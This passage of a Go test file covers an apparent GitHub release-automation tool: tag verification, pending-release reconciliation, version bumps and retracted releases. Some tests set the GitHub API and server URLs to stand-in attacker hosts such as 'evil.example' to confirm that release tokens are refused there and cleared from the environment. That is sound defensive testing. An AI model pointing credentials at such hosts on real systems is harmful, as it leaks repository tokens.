		cmd.Env = append(cmd.Env, "GIT_AUTHOR_NAME="+botAuthor)
		out, err := cmd.Output()
		if err != nil {
			t.Fatal(err)
		}
		merge := strings.TrimSpace(string(out))
		gittest.Run(t, other, "push", "-q", "origin", merge+":refs/heads/main")
		w.gh.created[merge] = true
		gittest.Run(t, w.origin, "update-ref", "refs/"+pendingRef("1.1.0"), side)
		if err := f.reconcile(context.Background(), io.Discard); err != nil {
			t.Fatalf("reconcile: %v", err)
		}
		if w.originRef("refs/tags/v1.1.0") != "" {
			t.Errorf("a merge was adopted as the base's release commit")
		}
	})
	t.Run("an attempt that never landed", func(t *testing.T) {
		w := newWorld(t)
		f, log := mustFlow(t, w)
		gittest.Run(t, w.origin, "update-ref", "refs/"+pendingRef("1.1.0"), w.baseSHA)
		if err := f.reconcile(context.Background(), io.Discard); err != nil {
			t.Fatal(err)
		}
		if refAt(w, pendingRef("1.1.0")) != "" || !strings.Contains(log.String(), "::notice::the attempt to release v1.1.0") {
			t.Errorf("the dead marker stayed, or no notice:\n%s", log)
		}
	})
	t.Run("a ref that looks like a marker is skipped", func(t *testing.T) {
		w := newWorld(t)
		f, log := mustFlow(t, w)
		gittest.Run(t, w.origin, "update-ref", "refs/tags/releaseflow-pending-v1.2.0-rc.1", w.baseSHA)
		gittest.Run(t, w.origin, "tag", "releaseflow-pending-vnext", w.baseSHA)
		if err := f.reconcile(context.Background(), io.Discard); err != nil {
			t.Fatalf("reconcile: %v", err)
		}
		if !strings.Contains(log.String(), "::notice::refs/tags/releaseflow-pending-v1.2.0-rc.1 is no pending marker") {
			t.Errorf("no notice:\n%s", log)
		}
	})
	t.Run("a tag named like a marker directory blocks nothing", func(t *testing.T) {
		w := newWorld(t)
		f, log := mustFlow(t, w)
		gittest.Run(t, w.origin, "tag", "releaseflow/done", w.firstSHA)
		gittest.Run(t, w.origin, "tag", "releaseflow/pending", w.firstSHA)
		w.prepare("1.1.0", punctuated, nil)
		if err := publishMain(w, f, collectCut(t, w, f)); err != nil {
			t.Fatalf("publish: %v\n%s", err, log)
		}
	})
}

// TestTheGateTagIsARecordedRelease is release.yml's and desktop-release.yml's
// ref job: only a release tag whose release this flow recorded publishes
// (S2-H1, S2-L1, S2-L4), from a full clone — a shallow one is an error,
// never a wrong answer (H1, probe P1).
func TestTheGateTagIsARecordedRelease(t *testing.T) {
	setup := func(t *testing.T) (*world, *flow, releaseCommit) {
		w := newWorld(t)
		f, _ := mustFlow(t, w)
		w.prepare("1.1.0", punctuated, nil)
		rc := pendingCommit(t, w, f)
		if err := f.tagRelease(context.Background(), rc); err != nil {
			t.Fatal(err)
		}
		return w, f, rc
	}
	t.Run("a pending release publishes, then a done one", func(t *testing.T) {
		w, f, rc := setup(t)
		var out bytes.Buffer
		if err := f.verifyTag(context.Background(), "refs/tags/v1.1.0", rc.SHA, &out); err != nil || out.String() != "version=1.1.0\n" {
			t.Fatalf("verify-tag (pending): %v %q", err, out.String())
		}
		if err := f.reconcile(context.Background(), io.Discard); err != nil {
			t.Fatal(err)
		}
		landOnMain(t, w, "fix: after", nil)
		out.Reset()
		if err := f.verifyTag(context.Background(), "refs/tags/v1.1.0", rc.SHA, &out); err != nil || out.String() != "version=1.1.0\n" {
			t.Fatalf("verify-tag (done, main moved): %v %q", err, out.String())
		}
	})
	t.Run("a shallow clone after main moved is an error, not a no", func(t *testing.T) {
		w, f, rc := setup(t)
		if err := f.reconcile(context.Background(), io.Discard); err != nil {
			t.Fatal(err)
		}
		landOnMain(t, w, "fix: after", nil)
		dir := filepath.Join(t.TempDir(), "ref-job")
		gittest.Run(t, filepath.Dir(dir), "init", "-q", dir)
		gittest.Run(t, dir, "remote", "add", "origin", "file://"+w.origin)
		gittest.Run(t, dir, "fetch", "-q", "--no-tags", "--depth=1", "origin", "+refs/heads/main:refs/remotes/origin/main")
		g := *f
		g.git = repo{dir: dir, env: gittest.Env()}
		err := g.verifyTag(context.Background(), "refs/tags/v1.1.0", rc.SHA, &bytes.Buffer{})
		if err == nil || !strings.Contains(err.Error(), "shallow") {
			t.Fatalf("verify-tag from a depth-1 clone = %v, want an error naming the shallow checkout", err)
		}
	})
	for _, tc := range []struct {
		name    string
		ref     string
		tamper  func(t *testing.T, w *world, rc releaseCommit) string
		wantErr string
	}{
		{name: "a dispatch on main", ref: "refs/heads/main", wantErr: "a dispatch on a branch publishes nothing"},
		{name: "a prerelease tag", ref: "refs/tags/v1.1.0-rc.1", wantErr: "only a release tag"},
		{name: "a leading zero", ref: "refs/tags/v01.1.0", wantErr: "only a release tag"},
		{name: "no marker: an orphan with a tag", ref: "refs/tags/v99.0.0", tamper: func(t *testing.T, w *world, rc releaseCommit) string {
			gittest.Run(t, w.origin, "tag", "-a", "-m", "x", "v99.0.0", rc.SHA)
			return rc.SHA
		}, wantErr: "v99.0.0 has no release this flow recorded"},
		{name: "a tag force-moved onto a later commit", ref: "refs/tags/v1.1.0", tamper: func(t *testing.T, w *world, rc releaseCommit) string {
			later := landOnMain(t, w, "fix: later", nil)
			gittest.Run(t, w.origin, "tag", "-f", "-a", "-m", "Release 1.1.0\n\n"+flowTrailer, "v1.1.0", later)
			return later
		}, wantErr: "the tag's parent"},
		{name: "the run is not at the tag", ref: "refs/tags/v1.1.0", tamper: func(t *testing.T, w *world, rc releaseCommit) string {
			return w.baseSHA
		}, wantErr: "the tag moved"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			w, f, rc := setup(t)
			sha := rc.SHA
			if tc.tamper != nil {
				sha = tc.tamper(t, w, rc)
			}
			err := f.verifyTag(context.Background(), tc.ref, sha, &bytes.Buffer{})
			if err == nil || !strings.Contains(err.Error(), tc.wantErr) {
				t.Fatalf("verify-tag error = %v, want %q", err, tc.wantErr)
			}
		})
	}
}

// TestCompatRefusesALineTheJobTokenCannotFinish (F12): main's tree passes; a
// tree whose release.yml has no dispatch trigger, or calls token-bureau,
// is refused.
func TestCompatRefusesALineTheJobTokenCannotFinish(t *testing.T) {
	w := newWorld(t)
	f, _ := mustFlow(t, w)
	if err := f.compat("HEAD", "main"); err != nil {
		t.Fatalf("main's tree: %v", err)
	}
	release, err := os.ReadFile(filepath.Join(w.work, workflowsDir, "release.yml"))
	if err != nil {
		t.Fatal(err)
	}
	for _, tc := range []struct{ name, from, to, want string }{
		{name: "release.yml without workflow_dispatch", from: "  workflow_dispatch:\n", to: "", want: "release.yml has no workflow_dispatch trigger"},
		{name: "release.yml calling token-bureau", from: "    steps:\n", to: "    steps:\n      - uses: SocialGouv/token-bureau@1ff14fd08c4972ea9c65a2b958c7ce41d4f28036 # main\n", want: "release.yml still calls token-bureau"},
	} {
		t.Run(tc.name, func(t *testing.T) {
			if !strings.Contains(string(release), tc.from) {
				t.Fatalf("release.yml has no %q to break", tc.from)
			}
			gittest.Run(t, w.work, "checkout", "-q", "-B", "release/v1", w.baseSHA)
			writeTree(t, w.work, map[string]string{workflowsDir + "/release.yml": strings.Replace(string(release), tc.from, tc.to, 1)})
			gittest.Run(t, w.work, "commit", "-q", "-am", "chore: an old line's release.yml")
			if err := f.compat("HEAD", "release/v1"); err == nil || !strings.Contains(err.Error(), tc.want) {
				t.Fatalf("compat error = %v, want %q", err, tc.want)
			}
		})
	}
}

// TestTheTokenGoesToGitHubOnly: the client of the real GitHub refuses any
// API host but api.github.com, and any server but https://github.com.
// TestTheReleaseAppsTokenIsReadOnceAndForPublishOnly drives the real
// newCommitter and newGitHub: the committer is built from
// RELEASE_COMMIT_TOKEN alone, which leaves the environment once read (no git
// or script child inherits it), an empty one or a foreign API host is
// refused, and the job token stays the fetch credential even when the app's
// token is set.
func TestTheReleaseAppsTokenIsReadOnceAndForPublishOnly(t *testing.T) {
	t.Setenv("GITHUB_API_URL", "https://api.github.com")
	t.Setenv("GITHUB_GRAPHQL_URL", "https://api.github.com/graphql")
	t.Setenv("GITHUB_SERVER_URL", "https://github.com")
	t.Setenv("GITHUB_REPOSITORY", fakeRepo)
	t.Setenv("GH_TOKEN", "job")
	t.Setenv("RELEASE_COMMIT_TOKEN", "app")
	_, r, err := newGitHub()
	if err != nil {
		t.Fatal(err)
	}
	if want := "AUTHORIZATION: basic " + base64.StdEncoding.EncodeToString([]byte("x-access-token:job")); r.auth != want {
		t.Errorf("the fetch credential is %q, want the job token's", r.auth)
	}
	c, err := newCommitter()
	if err != nil {
		t.Fatal(err)
	}
	if c.token != "app" {
		t.Errorf("the committer's token is %q, want RELEASE_COMMIT_TOKEN's", c.token)
	}
	if v, set := os.LookupEnv("RELEASE_COMMIT_TOKEN"); set {
		t.Errorf("RELEASE_COMMIT_TOKEN is still in the environment (%q): every child of publish inherits it", v)
	}
	if _, err := newCommitter(); err == nil || !strings.Contains(err.Error(), "RELEASE_COMMIT_TOKEN") {
		t.Errorf("an empty RELEASE_COMMIT_TOKEN: %v, want it named", err)
	}
	t.Setenv("RELEASE_COMMIT_TOKEN", "app")
	t.Setenv("GITHUB_API_URL", "https://evil.example")
	if _, err := newCommitter(); err == nil {
		t.Error("the release app's token was accepted for a foreign API host")
	}
}

func TestTheTokenGoesToGitHubOnly(t *testing.T) {
	if _, err := newGitHubClient("https://api.github.com", "https://api.github.com/graphql", fakeRepo, "t"); err != nil {
		t.Fatalf("api.github.com refused: %v", err)
	}
	for _, api := range []string{"https://uploads.github.com", "http://api.github.com", "https://api.github.com.evil.example", "https://evil.example"} {
		if _, err := newGitHubClient(api, "https://api.github.com/graphql", fakeRepo, "t"); err == nil {
			t.Errorf("%s accepted", api)
		}
	}
	t.Setenv("GITHUB_API_URL", "https://api.github.com")
	t.Setenv("GITHUB_GRAPHQL_URL", "https://api.github.com/graphql")
	t.Setenv("GITHUB_REPOSITORY", fakeRepo)
	t.Setenv("GH_TOKEN", "t")
	t.Setenv("GITHUB_SERVER_URL", "https://evil.example")
	if _, _, err := newGitHub(); err == nil {
		t.Error("a foreign server URL was accepted for the fetch credential")
	}
}

// TestTheDerivationEditsOnlyItsBytes: the bump changes package.json's
// top-level version value and no other byte, a nested "version" included;
// the chart its two lines.
func TestTheDerivationEditsOnlyItsBytes(t *testing.T) {
	src := "{\n  \"name\": \"x\",\n  \"deps\": {\"a\": {\"version\": \"9.9.9\"}},\n  \"version\" :  \"1.0.0\",\n  \"tail\": [1, 2]\n}\n"
	got, err := setPackageVersion([]byte(src), "1.1.0")
	if err != nil || string(got) != strings.Replace(src, `"1.0.0"`, `"1.1.0"`, 1) {
		t.Errorf("setPackageVersion = %q, %v", got, err)
	}
	chart := "apiVersion: v2\nversion: 1.0.0\nappVersion: \"1.0.0\"\ndependencies:\n  - version: 3.0.0\n"
	if got := string(setChartVersion([]byte(chart), "1.1.0")); got != "apiVersion: v2\nversion: 1.1.0\nappVersion: \"1.1.0\"\ndependencies:\n  - version: 3.0.0\n" {
		t.Errorf("setChartVersion = %q", got)
	}
}

// TestAncestryIsAnAnswerOrAnError (H1): `merge-base --is-ancestor` answers
// yes (0) or no (1); any other exit — a commit the clone lacks — is an
// error, never read as a no.
func TestAncestryIsAnAnswerOrAnError(t *testing.T) {
	w := newWorld(t)
	r := repo{dir: w.work, env: gittest.Env()}
	if on, err := r.isAncestor(w.firstSHA, w.baseSHA); err != nil || !on {
		t.Errorf("first is an ancestor of base: %v %v", on, err)
	}
	if on, err := r.isAncestor(w.baseSHA, w.firstSHA); err != nil || on {
		t.Errorf("base is no ancestor of first: %v %v", on, err)
	}
	if _, err := r.isAncestor(strings.Repeat("1", 40), w.baseSHA); err == nil {
		t.Errorf("an unknown commit answered instead of failing")
	}
}

// TestARetractedReleaseIsRefusedWithItsRemedy (M3): v1.1.0 published, then
// retracted — its tag, done marker and Release deleted — and a feat lands.
// The next cut is not guessed past the retraction: main's package.json
// says 1.1.0 and no tag carries it, so the plan refuses naming the remedy;
// once the tag is restored, the next release is 1.2.0.
func TestARetractedReleaseIsRefusedWithItsRemedy(t *testing.T) {
	w := newWorld(t)
	f, log := mustFlow(t, w)
	w.prepare("1.1.0", punctuated, nil)
	if err := publishMain(w, f, collectCut(t, w, f)); err != nil {
		t.Fatalf("publish: %v\n%s", err, log)
	}
	released := w.originRef("refs/tags/v1.1.0^{commit}")
	gittest.Run(t, w.origin, "tag", "-d", "v1.1.0")
	gittest.Run(t, w.origin, "update-ref", "-d", "refs/"+doneRef("1.1.0"))
	delete(w.gh.releases, "v1.1.0")
	tip := landOnMain(t, w, "feat: after the retraction", nil)
	_, err := f.plan(context.Background(), "main", "workflow_dispatch", "", "", "")
	if err == nil || !strings.Contains(err.Error(), "restore the tag v1.1.0") {
		t.Fatalf("plan after a retraction = %v, want the refusal naming the remedy", err)
	}
	gittest.Run(t, w.origin, "tag", "-a", "-m", "Release 1.1.0", "v1.1.0", released)
	p, err := f.plan(context.Background(), "main", "workflow_dispatch", "", "", "")
	if err != nil || p.Base != tip || p.Current != "1.1.0" {
		t.Fatalf("plan once the tag is restored = %+v, %v", p, err)
	}
	if v, _, err := f.accept("workflow_dispatch", "main", "", p.Current, "1.2.0", "1.2.0"); err != nil || v != "1.2.0" {
		t.Errorf("the next release after the restored tag = %q, %v, want 1.2.0", v, err)
	}
}

// recordTrueIntent records in the live run the intent publish would record
// for version with section on the world's base, by a dispatch with a blank
// input.
func recordTrueIntent(t *testing.T, w *world, version, section string) {
	t.Helper()
	var log bytes.Buffer
	f := w.flow(&log)
	if err := f.fetch("main"); err != nil {
		t.Fatal(err)
	}
	derived, err := f.derive(w.baseSHA, "main", version, section)
	if err != nil {
		t.Fatalf("derive: %v\n%s", err, log.String())
	}
	in := intent{Run: fakeRunID, Event: "workflow_dispatch", Branch: "main", Base: w.baseSHA, Version: version, Recommended: version, Change: changeDigest(derived)}
	w.gh.addArtifact(fakeRunID, intentArtifact, intentFile, in.encode())
}

// TestAReleaseIsProvedOnItsRecordedChangeWhateverMainBecame: verify-tag
// (the ref job of release.yml and desktop-release.yml) and reconcile run
// main's helper of their own moment — a re-run, a desktop dispatch days
// later, a pending release a later run finishes. Whatever main changed
// since the cut in what derives a release — the pins the release commit
// itself rewrote, a pin added or renamed, the corpus reader, the changelog
// header — the release is held to the change its run recorded, and is
// published and adopted (#4402). The world's flow is the cut's helper; a
// second flow over the same world is main's later one.
//
// Mutation seen red: findRelease re-deriving the commit again (the added
// pin, the renamed pin, the corpus reader and the header cases).
func TestAReleaseIsProvedOnItsRecordedChangeWhateverMainBecame(t *testing.T) {
	registry := func(r map[string]string) func(*flow) {
		return func(g *flow) { g.floors = func() map[string]string { return r } }
	}
	for _, tc := range []struct {
		name  string
		later map[string]string // what main lands after the release commit
		build func(g *flow)     // main's helper of that moment
	}{
		{"main carries the pins the release commit rewrote", nil, registry(map[string]string{"parser.ContractSince": "1.1.0"})},
		{"a pin added on main", map[string]string{"pkg/parser/probe.go": "package parser\n\nconst ProbeSince = \"9.9.9\"\n"},
			registry(map[string]string{"parser.ContractSince": "1.1.0", "parser.ProbeSince": "9.9.9"})},
		{"a pin renamed on main", map[string]string{"pkg/parser/floors.go": "package parser\n\nconst ContractSyntaxSince = \"1.1.0\"\n"},
			registry(map[string]string{"parser.ContractSyntaxSince": "1.1.0"})},
		{"main's corpus reader changed", nil, func(g *flow) {
			g.cutCorpus = func(root string) error {
				if err := fixtureCorpusCut(root); err != nil {
					return err
				}
				golden := filepath.Join(root, "internal", "mdcode", "testdata", "committed-reading.txt")
				b, err := os.ReadFile(golden)
				if err != nil {
					return err
				}
				return os.WriteFile(golden, append(b, "read by a later reader\n"...), 0o644)
			}
		}},
		{"main's changelog header changed", nil, func(g *flow) { g.header = fixtureHeader + " Edited." }},
	} {
		later := tc.later
		if later == nil {
			later = map[string]string{"README.md": "moved on\n"}
		}
		t.Run(tc.name+"/verify-tag", func(t *testing.T) {
			w := newWorld(t)
			f, log := mustFlow(t, w)
			w.prepare("1.1.0", punctuated, nil)
			if err := publishMain(w, f, collectCut(t, w, f)); err != nil {
				t.Fatalf("publish: %v\n%s", err, log)
			}
			landOnMain(t, w, "feat(parser): later work", later)
			g, after := mustFlow(t, w)
			tc.build(g)
			var out bytes.Buffer
			if err := g.verifyTag(context.Background(), "refs/tags/v1.1.0", w.originRef("refs/tags/v1.1.0^{commit}"), &out); err != nil || out.String() != "version=1.1.0\n" {
				t.Fatalf("verify-tag under a later main: %v (stdout %q)\n%s", err, out.String(), after)
			}
		})
		t.Run(tc.name+"/reconcile", func(t *testing.T) {
			w := newWorld(t)
			f, _ := mustFlow(t, w)
			w.prepare("1.1.0", punctuated, nil)
			pendingCommit(t, w, f)
			landOnMain(t, w, "feat(parser): later work", later)
			g, after := mustFlow(t, w)
			tc.build(g)
			if err := g.reconcile(context.Background(), io.Discard); err != nil {
				t.Fatalf("reconcile under a later main: %v\n%s", err, after)
			}
			if refAt(w, doneRef("1.1.0")) == "" || refAt(w, pendingRef("1.1.0")) != "" {
				t.Errorf("the pending release was not adopted: done %q pending %q\n%s", refAt(w, doneRef("1.1.0")), refAt(w, pendingRef("1.1.0")), after)
			}
		})
	}
}
